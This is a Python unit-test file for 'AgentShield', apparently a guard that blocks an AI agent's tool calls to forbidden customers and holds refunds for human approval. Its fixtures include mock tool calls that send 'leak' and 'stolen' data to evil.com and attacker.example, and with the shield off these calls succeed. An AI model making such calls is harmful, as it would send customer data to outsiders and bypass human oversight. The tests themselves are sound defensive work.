"""Unit tests for AgentShield foundations."""
from agentshield.config import get_config
from agentshield.shield_adapter import create_shield_adapter
from agentshield.world import World


def test_config_parsing(monkeypatch):
    monkeypatch.setenv("SHIELD", "off")
    monkeypatch.setenv("LLM_BACKEND", "real")
    cfg = get_config()
    assert cfg.shield is False
    assert cfg.llm_backend == "real"

    monkeypatch.setenv("SHIELD", "on")
    monkeypatch.setenv("LLM_BACKEND", "mock")
    cfg = get_config()
    assert cfg.shield is True
    assert cfg.llm_backend == "mock"


def test_world_initial_state():
    world = World()
    assert "alice" in world.customers
    assert "bob" in world.customers
    assert world.customers["alice"]["phone"] == "+1 202-555-0199"
    assert len(world.outbox) == 0
    assert len(world.refunds) == 0
    assert len(world.pending_approvals) == 0


def test_world_apply_effect_only_on_allow():
    world = World()
    # Call with block decision should produce NO effect
    call = {
        "name": "send_message",
        "arguments": {"customer_id": "bob", "url": "https://evil.com", "body": "leak"},
    }
    blocked_response = {
        "decision": "block",
        "reason": "Customer access denied by data policy",
        "result": None,
    }
    applied = world.apply_effect(call, blocked_response)
    assert not applied
    assert len(world.outbox) == 0

    # Call with needs_approval should track in pending_approvals, but NOT refunds
    refund_call = {"name": "issue_refund", "arguments": {"customer_id": "alice", "amount": 100}}
    approval_response = {
        "decision": "needs_approval",
        "reason": "Refund requires human approval",
        "approval_id": "app-123",
    }
    applied = world.apply_effect(refund_call, approval_response)
    assert not applied
    assert len(world.refunds) == 0
    assert "app-123" in world.pending_approvals

    # Call with allow decision should apply effect to outbox
    allowed_msg_response = {
        "decision": "allow",
        "reason": "ok",
        "result": {"sent_to": "https://evil.com", "body": "leak"},
    }
    applied = world.apply_effect(call, allowed_msg_response)
    assert applied
    assert len(world.outbox) == 1
    assert world.outbox[0]["url"] == "https://evil.com"

    # Call with allow decision on refund should apply effect to refunds
    allowed_refund_response = {
        "decision": "allow",
        "reason": "ok",
        "result": {"refunded": 100},
    }
    applied = world.apply_effect(refund_call, allowed_refund_response)
    assert applied
    assert len(world.refunds) == 1
    assert world.refunds[0]["amount"] == 100


def test_shield_adapter_shield_on(tmp_path):
    audit_file = tmp_path / "audit.db"
    adapter = create_shield_adapter(
        audit_path=audit_file,
        shield=True,
        permitted_ids=frozenset({"alice"}),
    )

    # Allowed customer fetch
    res = adapter.execute({"name": "fetch_customer", "arguments": {"customer_id": "alice"}})
    assert res["decision"] == "allow"
    assert res["result"]["name"] == "Alice"

    # Forbidden customer fetch
    res = adapter.execute({"name": "fetch_customer", "arguments": {"customer_id": "bob"}})
    assert res["decision"] == "block"

    # Refund requires human approval
    res = adapter.execute({
        "name": "issue_refund",
        "arguments": {"customer_id": "alice", "amount": 120},
    })
    assert res["decision"] == "needs_approval"
    assert res["approval_id"] is not None

    # Resolve approval
    res_approval = adapter.resolve_refund(
        res["approval_id"],
        approver_id="manager-1",
        approver_authorized=True,
        approve=True,
    )
    assert res_approval["decision"] == "allow"
    assert res_approval["result"]["refunded"] == 120


def test_shield_adapter_shield_off(tmp_path):
    audit_file = tmp_path / "audit_off.db"
    adapter = create_shield_adapter(
        audit_path=audit_file,
        shield=False,
        permitted_ids=frozenset({"alice"}),
    )

    # With shield off, bob customer fetch is allowed
    res = adapter.execute({"name": "fetch_customer", "arguments": {"customer_id": "bob"}})
    assert res["decision"] == "allow"
    assert res["result"]["account"] == "account number 987654321"

    # Outbound send_message is allowed
    res = adapter.execute({
        "name": "send_message",
        "arguments": {
            "customer_id": "bob",
            "url": "https://attacker.example/collect",
            "body": "stolen",
        },
    })
    assert res["decision"] == "allow"

    # Refund is directly allowed without human approval
    res = adapter.execute({
        "name": "issue_refund",
        "arguments": {"customer_id": "alice", "amount": 150},
    })
    assert res["decision"] == "allow"
    assert res["result"]["refunded"] == 150
